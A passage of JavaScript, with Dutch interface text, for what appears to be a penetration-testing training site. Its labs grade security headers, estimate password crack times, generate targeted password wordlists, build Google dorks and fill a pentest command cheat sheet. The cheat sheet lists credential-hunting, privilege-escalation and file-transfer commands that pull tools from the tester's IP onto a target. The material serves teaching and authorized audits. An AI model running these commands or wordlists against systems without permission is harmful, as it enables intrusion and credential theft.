      const r = analyseHeaders(ta.value); out.innerHTML = '';
      out.append(el('div', { class: 'hq-grade' }, [el('span', { class: 'g', text: r.grade }), el('div', {}, [el('div', { class: 'num', text: r.score + ' / 100' }), el('div', { class: 'found-note', style: 'margin:0', text: 'Een cijfer voor de headers alleen, niet voor de hele site.' })])]));
      const ul = el('ul', { class: 'hq-checks' });
      r.res.forEach((x) => ul.append(el('li', {}, [verdict(x.ok, x.ok === true ? 'Goed' : x.ok === false ? 'Mist' : 'Zwak'), el('div', {}, [el('strong', { text: x.name }), el('p', { text: x.text })])])));
      out.append(ul);
    }
    ta.addEventListener('input', run);
    wrap.append(el('label', { text: 'Plak de headers van een antwoord (curl -I https://site, of het tabblad Netwerk in je browser)' }), ta, out);
    run();
    container.append(shell('<b>Security-header-check</b> — wat vertelt een antwoord over de verdediging?', wrap));
  });

  // =====================================================================
  //  Entropie en kraaktijd
  // =====================================================================
  // Orde van grootte voor één high-end consumenten-GPU (hashcat-benchmarks, 2024–2026).
  const SPEEDS = [
    ['NTLM', 2.8e11, 'Windows-wachtwoordhash, ongezouten en razendsnel'], ['MD5', 1.6e11, 'Nog vaak in oude webapps'], ['SHA-1', 5e10, ''], ['SHA-256', 2.2e10, 'Ongezouten SHA-256 is nog steeds snel'],
    ['sha512crypt ($6$)', 3e6, 'Linux /etc/shadow, 5000 rondes'], ['bcrypt (cost 10)', 6e3, 'Traag met opzet'], ['Argon2id (64 MiB)', 1e3, 'Traag én geheugenintensief'],
  ];
  const COMMON = ['wachtwoord', 'password', 'welkom', 'qwerty', 'admin', 'zomer', 'winter', 'lente', 'herfst', 'voetbal', 'ajax', 'feyenoord', 'psv', 'geheim', 'letmein', 'iloveyou', 'monkey', 'dragon', 'master', 'hallo', 'test', 'abc', 'azerty', 'liefde', 'schatje'];
  function fmtDur(s) {
    if (!isFinite(s)) return 'oneindig';
    if (s < 1) return 'direct';
    const u = [['eeuw', 3153600000, 'eeuwen'], ['jaar', 31536000, 'jaar'], ['dag', 86400, 'dagen'], ['uur', 3600, 'uur'], ['min', 60, 'min'], ['s', 1, 's']];
    for (const [one, sec, many] of u) if (s >= sec) { const v = s / sec; if (one === 'eeuw' && v > 1e6) return 'meer dan een miljoen eeuwen'; return (v < 10 ? v.toFixed(1).replace('.', ',') : Math.round(v).toLocaleString('nl-NL')) + ' ' + (v >= 2 ? many : one); }
    return 'direct';
  }
  function analysePw(pw) {
    const len = [...pw].length;
    const freq = {}; [...pw].forEach((c) => { freq[c] = (freq[c] || 0) + 1; });
    let H = 0; Object.values(freq).forEach((f) => { const p = f / len; H -= p * Math.log2(p); });
    const sets = []; let N = 0;
    if (/[a-z]/.test(pw)) { sets.push('a–z'); N += 26; } if (/[A-Z]/.test(pw)) { sets.push('A–Z'); N += 26; } if (/[0-9]/.test(pw)) { sets.push('0–9'); N += 10; } if (/[^a-zA-Z0-9]/.test(pw)) { sets.push('symbolen'); N += 33; }
    const bits = len ? len * Math.log2(Math.max(N, 1)) : 0;
    const low = pw.toLowerCase().replace(/[@4]/g, 'a').replace(/3/g, 'e').replace(/[0]/g, 'o').replace(/[1!]/g, 'i').replace(/\$/g, 's');
    const warn = [];
    const word = COMMON.find((w) => low.includes(w)); if (word) warn.push('Bevat het veelgebruikte woord "' + word + '" (ook met l33t-vervangingen). Een woordenlijst met regels vindt dit in seconden, ongeacht de zoekruimte.');
    if (/(19|20)\d\d/.test(pw)) warn.push('Bevat een jaartal. Regels als "woord + jaar" proberen dat als eerste.');
    if (/^[A-Z][a-z]+\d+[^a-zA-Z0-9]?$/.test(pw)) warn.push('Het patroon Hoofdletter + woord + cijfers + leesteken is precies wat een wachtwoordbeleid afdwingt, en dus wat aanvallers als eerste proberen.');
    if (/(.)\1\1/.test(pw)) warn.push('Drie of meer dezelfde tekens op rij.');
    if (/qwer|asdf|zxcv|1234|abcd|azer/i.test(pw)) warn.push('Een toetsenbordpatroon of oplopende reeks.');
    return { len, H, Htot: H * len, sets, N, bits, warn };
  }
  CS.hackerData.analysePw = analysePw;
  CS.registerLab('entropy', function (container, cfg) {
    const wrap = el('div', { class: 'lab-pad' });
    const inp = el('input', { type: 'text', value: cfg.value || 'Zomer2024!', spellcheck: 'false', autocomplete: 'off', 'aria-label': 'Wachtwoord, token of tekenreeks' });
    const out = el('div', {});
    function run() {
      const r = analysePw(inp.value); out.innerHTML = '';
      const row = el('div', { class: 'stat-row' }, [
        CS.api.stat(String(r.len), 'tekens'), CS.api.stat(r.H.toFixed(2).replace('.', ','), 'bits per teken (Shannon)'),
        CS.api.stat(String(r.N || 0), 'tekenset (' + (r.sets.join(', ') || 'leeg') + ')'), CS.api.stat(r.bits.toFixed(1).replace('.', ','), 'bits zoekruimte'),
      ]);
      out.append(row);
      const tb = el('tbody');
      const space = Math.pow(2, r.bits);
      SPEEDS.forEach(([alg, sp, note]) => tb.append(el('tr', {}, [el('td', {}, [el('strong', { text: alg }), note ? el('div', { class: 'found-note', style: 'margin:0', text: note }) : null]), el('td', { class: 'num', text: sp >= 1e9 ? (sp / 1e9).toLocaleString('nl-NL', { maximumFractionDigits: 1 }) + ' GH/s' : sp >= 1e6 ? (sp / 1e6).toLocaleString('nl-NL') + ' MH/s' : (sp / 1e3).toLocaleString('nl-NL') + ' kH/s' }), el('td', { class: 'num', text: fmtDur(space / 2 / sp) }), el('td', { class: 'num', text: fmtDur(space / sp) })])));
      out.append(el('table', { class: 'hq-table' }, [el('thead', {}, el('tr', {}, [el('th', { text: 'Hash-algoritme' }), el('th', { text: 'Snelheid (1 GPU)' }), el('th', { text: 'Brute force, gemiddeld' }), el('th', { text: 'Brute force, uiterlijk' })])), tb]));
      if (r.warn.length) out.append(el('div', { class: 'callout warn' }, [el('p', { text: 'De zoekruimte is een bovengrens. Aanvallers beginnen niet bij aaaa maar bij woordenlijsten en patronen:' }), el('ul', {}, r.warn.map((w) => el('li', { text: w })))]));
      out.append(el('p', { class: 'found-note', text: 'Shannon-entropie meet hoe gevarieerd de tekens zijn die er staan; de zoekruimte (lengte × log2 tekenset) meet hoeveel combinaties brute force moet proberen. Snelheden zijn een orde van grootte voor één moderne GPU; een kraakrig met acht kaarten is acht keer zo snel. Je invoer verlaat de browser niet.' }));
    }
    inp.addEventListener('input', run);
    wrap.append(el('label', { text: 'Wachtwoord, token of willekeurige tekenreeks' }), inp, out);
    run();
    container.append(shell('<b>Entropie en kraaktijd</b> — waarom een trage hash meer helpt dan een extra leesteken', wrap));
  });

  // =====================================================================
  //  Woordenlijst-generator (regels, voor een bevoegde audit)
  // =====================================================================
  CS.registerLab('wordlist', function (container, cfg) {
    const wrap = el('div', { class: 'lab-pad' });
    const ta = el('textarea', { rows: '4', spellcheck: 'false', 'aria-label': 'Trefwoorden' }); ta.value = (cfg.words || ['bakkerij', 'jansen', 'utrecht']).join('\n');
    const R = { cap: true, upper: false, leet: false, rev: false, combo: false, num: true, year: true, sym: true };
    const RULES = [['cap', 'Eerste letter hoofdletter'], ['upper', 'HOOFDLETTERS'], ['leet', 'l33t (a→@, e→3, o→0, i→1, s→$)'], ['rev', 'Omgekeerd'], ['combo', 'Twee woorden aan elkaar'], ['num', '+ 0–99'], ['year', '+ jaar 1970–2027'], ['sym', '+ ! ? . @ #']];
    const chips = el('div', { class: 'chip-row' });
    const btns = RULES.map(([k, l]) => { const b = el('button', { class: 'chip', text: l, 'aria-pressed': 'false', onclick: () => { R[k] = !R[k]; run(); } }); b.__k = k; chips.append(b); return b; });
    const stats = el('div', { class: 'found-note' }); const pre = el('div', { class: 'lab-out hq-wordout' });
    const MAX = 100000; let last = [];
    const dl = el('button', { class: 'btn small', text: 'Download als .txt', onclick: () => { const blob = new Blob([last.join('\n') + '\n'], { type: 'text/plain' }); const a = el('a', { href: URL.createObjectURL(blob), download: 'woordenlijst.txt' }); document.body.append(a); a.click(); a.remove(); setTimeout(() => URL.revokeObjectURL(a.href), 1000); } });
    function run() {
      btns.forEach((b) => { b.classList.toggle('on', R[b.__k]); b.setAttribute('aria-pressed', String(R[b.__k])); });
      const words = [...new Set(ta.value.split(/[\s,;]+/).map((w) => w.trim()).filter(Boolean))].slice(0, 40);
      let base = new Set(words.map((w) => w.toLowerCase()));
      if (R.combo) words.forEach((a) => words.forEach((b) => { if (a !== b) base.add((a + b).toLowerCase()); }));
      let forms = new Set();
      base.forEach((w) => {
        forms.add(w);
        if (R.cap) forms.add(w[0].toUpperCase() + w.slice(1));
        if (R.upper) forms.add(w.toUpperCase());
        if (R.rev) forms.add([...w].reverse().join(''));
      });
      if (R.leet) [...forms].forEach((w) => forms.add(w.replace(/a/gi, '@').replace(/e/gi, '3').replace(/o/gi, '0').replace(/i/gi, '1').replace(/s/gi, '$')));
      const suffixes = [''];
      if (R.num) for (let i = 0; i < 100; i++) suffixes.push(String(i));
      if (R.year) for (let y = 1970; y <= 2027; y++) suffixes.push(String(y));
      const syms = R.sym ? ['', '!', '?', '.', '@', '#'] : [''];
      const out = []; let total = 0;
      for (const f of forms) for (const s of suffixes) for (const y of syms) { total++; if (out.length < MAX) out.push(f + s + y); }
      last = out;
      stats.textContent = total.toLocaleString('nl-NL') + ' kandidaten' + (total > MAX ? ' (download afgekapt op ' + MAX.toLocaleString('nl-NL') + ')' : '') + ' uit ' + words.length + ' trefwoorden. Elke regel vermenigvuldigt: zo zie je waarom een profielgerichte lijst klein en raak is, en een blinde lijst groot en traag.';
      pre.textContent = out.slice(0, 400).join('\n') + (out.length > 400 ? '\n…' : '');
    }
    ta.addEventListener('input', run);
    wrap.append(el('label', { text: 'Trefwoorden uit je verkenning (bedrijfsnaam, plaats, product, jaartal)' }), ta, el('label', { text: 'Regels' }), chips, stats, pre, dl,
      el('div', { class: 'callout warn' }, [el('p', { text: 'Alleen voor een wachtwoordaudit met schriftelijke opdracht, of voor je eigen lab. Inloggen met geraden wachtwoorden op andermans account is computervredebreuk, ook als het lukt.' })]));
    run();
    container.append(shell('<b>Woordenlijst-generator</b> — zo denkt een aanvaller over het wachtwoord van een bedrijf', wrap));
  });

  // =====================================================================
  //  Dork-bouwer (passieve OSINT)
  // =====================================================================
  const DORKS = [
    ['Alle geïndexeerde pagina\'s', 'site:{d}', 'Hoe groot is de zichtbare aanvalsoppervlakte? Vergelijk het aantal met wat de klant denkt dat er online staat.'],
    ['Subdomeinen behalve www', 'site:*.{d} -site:www.{d}', 'Vergeten test-, acceptatie- en beheeromgevingen.'],
    ['Documenten', 'site:{d} (filetype:pdf OR filetype:docx OR filetype:xlsx OR filetype:pptx)', 'Metadata (auteurs, gebruikersnamen, software) en interne informatie.'],
    ['Inlogpagina\'s', 'site:{d} (inurl:login OR inurl:signin OR intitle:"inloggen" OR inurl:admin)', 'Welke ingangen zijn er? Staat er een beheerpaneel open?'],
    ['Mappenoverzicht', 'site:{d} intitle:"index of"', 'Webservers die de inhoud van een map tonen: vaak back-ups of logbestanden.'],
    ['Configuratie en back-ups', 'site:{d} (ext:env OR ext:bak OR ext:sql OR ext:old OR ext:log OR ext:conf)', 'Bestanden die nooit online hadden mogen staan.'],
    ['Foutmeldingen', 'site:{d} ("Warning: mysql" OR "stack trace" OR "Fatal error" OR "Exception")', 'Foutpagina\'s lekken paden, versies en soms query\'s.'],
    ['API-documentatie', 'site:{d} (inurl:swagger OR inurl:api-docs OR inurl:openapi OR inurl:graphql)', 'Een beschrijving van elke API-route is een kaart voor een tester.'],
    ['Code en plakbakken', '"{d}" (site:github.com OR site:gitlab.com OR site:pastebin.com)', 'Uitgelekte code, sleutels of configuratie met de domeinnaam erin.'],
    ['Vacatures', 'site:linkedin.com/jobs "{c}"', 'Welke technologie gebruiken ze? Vacatures noemen vaak de hele stack.'],
  ];
  CS.registerLab('dork', function (container, cfg) {
    const wrap = el('div', { class: 'lab-pad' });
    const d = el('input', { type: 'text', value: cfg.domain || 'voorbeeld.nl', spellcheck: 'false', 'aria-label': 'Domein' });
    const list = el('div', {});
    function run() {
      const dom = d.value.trim().replace(/^https?:\/\//, '').replace(/\/.*$/, '') || 'voorbeeld.nl';
      const comp = dom.split('.')[0];
      list.innerHTML = '';
      DORKS.forEach(([t, q, why]) => {
        const query = q.replace(/\{d\}/g, dom).replace(/\{c\}/g, comp);
        const cb = el('button', { class: 'btn small', text: 'Kopieer' }); cb.addEventListener('click', () => copyText(query, cb));
        list.append(el('div', { class: 'hq-dork' }, [el('div', {}, [el('strong', { text: t }), el('p', { text: why })]), el('div', { class: 'hq-cmdrow' }, [el('div', { class: 'sqlquery hq-cmd', text: query }), cb, el('a', { class: 'btn small', href: 'https://www.google.com/search?q=' + encodeURIComponent(query), target: '_blank', rel: 'noopener noreferrer', text: 'Zoek' })])]));
      });
    }
    d.addEventListener('input', run);
    wrap.append(el('label', { text: 'Domein (je eigen domein of een domein uit je scope)' }), d, list,
      el('p', { class: 'found-note', text: 'Dit is passieve verkenning: je vraagt een zoekmachine wat die al weet, het doel merkt niets. Wat je vindt, open je alleen als het binnen je opdracht valt. Op "Zoek" opent je eigen browser de zoekmachine; de dojo stuurt zelf niets.' }));
    run();
    container.append(shell('<b>Dork-bouwer</b> — wat weet een zoekmachine al over je doel?', wrap));
  });

  // =====================================================================
  //  Commandospiekbrief (doel en eigen IP vullen zich in)
  // =====================================================================
  const CHEATS = [
    ['recon', 'Hosts vinden op een subnet', 'nmap -sn {net}', 'Ping-sweep: welke hosts staan aan?'],
    ['recon', 'Snelle eerste poortscan', 'nmap -sC -sV -oA eerste {doel}', 'Top 1000, versies en standaardscripts, uitvoer bewaard.'],
    ['recon', 'Alle TCP-poorten', 'nmap -p- --min-rate 1000 -oA alle {doel}', 'Vind diensten op ongebruikelijke poorten. Daarna -sC -sV op wat open is.'],
    ['recon', 'UDP, de belangrijkste', 'sudo nmap -sU --top-ports 20 {doel}', 'SNMP, DNS, TFTP: vaak vergeten.'],
    ['recon', 'DNS: records en zone transfer', 'dig any {dom} @{doel}\ndig axfr {dom} @{doel}', 'Lukt AXFR, dan heb je in één keer alle hostnamen.'],
    ['recon', 'Certificaatlogboek (passief)', 'curl -s "https://crt.sh/?q=%25.{dom}&output=json"', 'Subdomeinen uit Certificate Transparency, zonder het doel aan te raken.'],
    ['recon', 'Banner grabben', 'nc -nv {doel} 21', 'Verbind en lees wat de dienst over zichzelf vertelt.'],
    ['recon', 'Versie opzoeken in exploit-database', 'searchsploit "vsftpd 2.3"', 'Lokaal zoeken in Exploit-DB. Lees altijd wat iets doet voordat je het gebruikt.'],
    ['web', 'Technologie herkennen', 'whatweb http://{doel}\ncurl -I http://{doel}', 'Webserver, CMS, frameworks en headers.'],
    ['web', 'Mappen zoeken', 'gobuster dir -u http://{doel} -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak', 'Verborgen paden en bestanden met een woordenlijst.'],
    ['web', 'Fuzzen met ffuf', 'ffuf -u http://{doel}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt -fc 404', 'Snel en flexibel; FUZZ wordt vervangen door elk woord.'],
    ['web', 'Virtuele hosts zoeken', 'ffuf -u http://{doel} -H "Host: FUZZ.{dom}" -w subdomains.txt -fs 0', 'Dezelfde IP, andere site. Filter op de standaardgrootte.'],
    ['web', 'robots.txt en .git', 'curl http://{doel}/robots.txt\ncurl -s http://{doel}/.git/HEAD', 'Wat wil de site niet laten indexeren? Staat de broncode online?'],
    ['web', 'TLS controleren', 'testssl.sh https://{dom}', 'Protocolversies, ciphers en certificaat.'],
    ['web', 'Verkeer via Burp sturen', 'curl -x http://127.0.0.1:8080 -k https://{dom}/', 'Elk verzoek door je proxy, zodat je het kunt herhalen en aanpassen.'],
    ['web', 'WordPress scannen', 'wpscan --url http://{doel} -e vp,u', 'Kwetsbare plugins en gebruikersnamen (alleen binnen scope).'],
    ['smb', 'Shares opsommen', 'smbclient -L //{doel} -N', 'Met -N zonder wachtwoord: werkt een null session?'],
    ['smb', 'Share openen', 'smbclient //{doel}/share -N', 'Daarna ls, get bestand, recurse ON en mget *.'],
    ['smb', 'Alles in één keer (enum4linux-ng)', 'enum4linux-ng -A {doel}', 'Gebruikers, groepen, shares, wachtwoordbeleid.'],
    ['smb', 'NetExec: shares en signing', 'netexec smb {net}\nnetexec smb {doel} -u gast -p "" --shares', 'Overzicht van een heel subnet, inclusief SMB-signing.'],
    ['smb', 'Rechten per share', 'smbmap -H {doel}', 'Waar mag je lezen, waar schrijven?'],
    ['smb', 'Domein via LDAP', 'ldapsearch -x -H ldap://{doel} -s base namingcontexts', 'Welk domein? Mag een anonieme bind?'],
    ['linux', 'Wie ben ik?', 'id; whoami; hostname; uname -a', 'Groepen (docker, lxd, adm, sudo) zeggen veel.'],
    ['linux', 'sudo-rechten', 'sudo -l', 'Welke commando\'s mag je als root draaien? Zoek ze daarna op in GTFOBins.'],
    ['linux', 'SUID-bestanden', 'find / -perm -4000 -type f 2>/dev/null', 'Programma\'s die met de rechten van de eigenaar draaien.'],
    ['linux', 'Capabilities', 'getcap -r / 2>/dev/null', 'Een binary met cap_setuid is bijna net zo goed als SUID-root.'],
    ['linux', 'Geplande taken', 'cat /etc/crontab; ls -la /etc/cron.*; systemctl list-timers', 'Een script dat root draait en jij mag wijzigen.'],
    ['linux', 'Schrijfbare bestanden van anderen', 'find / -writable -type f -not -path "/proc/*" 2>/dev/null | grep -v "^/home/$USER"', 'Configuratie of scripts die je niet zou mogen aanpassen.'],
    ['linux', 'Wachtwoorden in bestanden', 'grep -rIi "password" /var/www /opt /etc 2>/dev/null | head', 'Databasewachtwoorden in configuratie worden vaak hergebruikt.'],
    ['linux', 'Processen volgen zonder root', './pspy64', 'Ziet cronjobs en commando\'s van andere gebruikers voorbijkomen.'],
    ['linux', 'Interne poorten', 'ss -tlnp', 'Diensten die alleen op localhost luisteren: een database of beheerpaneel.'],
    ['windows', 'Wie ben ik?', 'whoami /all', 'Groepen en privileges. SeImpersonatePrivilege is een bekend opstapje.'],
    ['windows', 'Systeem en patches', 'systeminfo', 'Versie, build en geïnstalleerde updates.'],
    ['windows', 'Diensten en hun pad', 'Get-CimInstance Win32_Service | Select Name,StartName,PathName', 'Een pad met spaties zonder aanhalingstekens, of een map waar je mag schrijven.'],
    ['windows', 'Geplande taken', 'schtasks /query /fo LIST /v', 'Taken die als SYSTEM draaien met een script dat jij kunt aanpassen.'],
    ['windows', 'Opgeslagen inloggegevens', 'cmdkey /list', 'Gegevens die Windows voor je bewaart.'],
    ['windows', 'Domein: wie ben ik en wie zijn de beheerders?', 'net user %USERNAME% /domain\nnet group "Domain Admins" /domain', 'De eerste vragen in een AD-omgeving.'],
    ['windows', 'Netwerk en luisterende poorten', 'ipconfig /all\nnetstat -ano', 'Een tweede netwerkkaart is een weg naar een volgend segment.'],
    ['windows', 'PowerShell-geschiedenis', 'type %APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt', 'Beheerders typen soms wachtwoorden in de console.'],
    ['transfer', 'Bestanden aanbieden vanaf je eigen machine', 'python3 -m http.server 8000', 'Een webserver in de huidige map, op {mijn}:8000.'],
    ['transfer', 'Ophalen op Linux', 'wget http://{mijn}:8000/bestand\ncurl -O http://{mijn}:8000/bestand', 'Haal je tools op het doel binnen.'],
    ['transfer', 'Ophalen op Windows', 'Invoke-WebRequest http://{mijn}:8000/bestand -OutFile bestand', 'PowerShell; certutil kan het ook, maar wordt vaker gedetecteerd.'],
    ['transfer', 'Kopiëren via SSH', 'scp gebruiker@{doel}:/pad/bestand .', 'Als je SSH-toegang hebt: versleuteld en eenvoudig.'],
    ['transfer', 'Controleren of het goed overkwam', 'sha256sum bestand', 'Vergelijk de hash aan beide kanten. Ook je bewijs voor het rapport.'],
  ];
  const CATS = [['recon', 'Verkenning'], ['web', 'Web'], ['smb', 'SMB en AD'], ['linux', 'Linux-enumeratie'], ['windows', 'Windows-enumeratie'], ['transfer', 'Bestanden overzetten']];
  CS.hackerData.cheats = CHEATS;
  CS.registerLab('cheatsheet', function (container, cfg) {
    const wrap = el('div', { class: 'lab-pad' });
    const st = CS.api.store(); st.hq = st.hq || {};
    const V = { doel: st.hq.target || '10.10.20.5', mijn: st.hq.myip || '10.10.14.2', dom: st.hq.domain || 'voorbeeld.nm.lab' };
    let cat = cfg.category || 'all';
    const q = el('input', { type: 'text', placeholder: 'Zoek, bijv. suid, shares, vhost', 'aria-label': 'Zoek in de spiekbrief' });
    const fields = [['doel', 'Doel-IP'], ['mijn', 'Jouw IP (tun0)'], ['dom', 'Domein']].map(([k, l]) => {
      const i = el('input', { type: 'text', value: V[k], spellcheck: 'false', 'aria-label': l });
      i.addEventListener('input', () => { V[k] = i.value.trim(); const s = CS.api.store(); s.hq = s.hq || {}; s.hq[{ doel: 'target', mijn: 'myip', dom: 'domain' }[k]] = V[k]; CS.api.save(); draw(); });
      return el('div', {}, [el('label', { text: l }), i]);
    });
    const chips = el('div', { class: 'chip-row' });
    const list = el('div', {});
    function fill(c) { const net = V.doel.replace(/\.\d+$/, '.0/24'); return c.replace(/\{doel\}/g, V.doel || '<doel>').replace(/\{mijn\}/g, V.mijn || '<jouw-ip>').replace(/\{dom\}/g, V.dom || '<domein>').replace(/\{net\}/g, net); }
    function draw() {
      chips.innerHTML = '';
      [['all', 'Alles']].concat(CATS).forEach(([k, l]) => chips.append(el('button', { class: 'chip' + (cat === k ? ' on' : ''), 'aria-pressed': String(cat === k), text: l, onclick: () => { cat = k; draw(); } })));
      const t = q.value.trim().toLowerCase();
      list.innerHTML = '';
      CATS.forEach(([k, l]) => {
        if (cat !== 'all' && cat !== k) return;
        const items = CHEATS.filter((c) => c[0] === k && (!t || (c[1] + ' ' + c[2] + ' ' + c[3]).toLowerCase().includes(t)));
        if (!items.length) return;
        list.append(el('h4', { text: l }));
        items.forEach(([, title, cmd, note]) => {
          const filled = fill(cmd);
          const cb = el('button', { class: 'btn small', text: 'Kopieer' }); cb.addEventListener('click', () => copyText(filled, cb));
          list.append(el('div', { class: 'hq-cheat' }, [el('div', { class: 'hq-cheat-t' }, [el('strong', { text: title }), el('span', { text: fill(note) })]), el('div', { class: 'hq-cmdrow' }, [el('pre', { class: 'sqlquery hq-cmd', text: filled }), cb])]));
        });
      });
      if (!list.children.length) list.append(el('p', { class: 'found-note', text: 'Niets gevonden.' }));
    }
    q.addEventListener('input', draw);
    wrap.append(el('div', { class: 'hq-fields' }, fields), q, chips, list,
      el('p', { class: 'found-note', text: 'Enumeratie en gereedschap dat in elke pentestcursus staat. Er staan bewust geen exploits of reverse shells in: die hoor je per situatie te begrijpen, niet te plakken. Gebruik alles alleen binnen je scope.' }));
    draw();
    container.append(shell('<b>Commandospiekbrief</b> — jouw doel en IP staan er al in', wrap));
  });
})();
